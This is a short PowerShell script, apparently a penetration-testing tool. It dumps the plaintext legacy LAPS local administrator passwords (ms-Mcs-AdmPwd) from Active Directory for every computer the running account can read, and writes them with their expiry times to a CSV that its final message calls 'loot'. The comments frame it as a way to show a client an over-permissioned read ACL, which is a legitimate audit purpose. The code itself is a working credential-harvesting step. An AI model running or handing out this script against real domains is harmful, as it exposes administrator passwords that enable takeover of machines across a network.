# Reads ms-Mcs-AdmPwd (legacy LAPS) for every computer the current account
# has read rights to - a fast way to show a client exactly how far an
# over-permissioned LAPS read ACL actually reaches. Returns nothing for
# accounts that correctly lack the read right - that's the expected/good
# result, not a script failure. For Windows LAPS (2023+), check
# msLAPS-Password instead.

Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd, ms-Mcs-AdmPwdExpirationTime |
    Where-Object { $_.'ms-Mcs-AdmPwd' } |
    Select-Object Name,
                  @{N='Password';E={$_.'ms-Mcs-AdmPwd'}},
                  @{N='Expires';E={[DateTime]::FromFileTime($_.'ms-Mcs-AdmPwdExpirationTime')}} |
    Export-Csv -NoTypeInformation -Path "$pwd\laps-passwords-readable.csv"

Write-Host "Wrote laps-passwords-readable.csv - treat this file itself as loot, encrypt/delete per the engagement's data-handling rules."
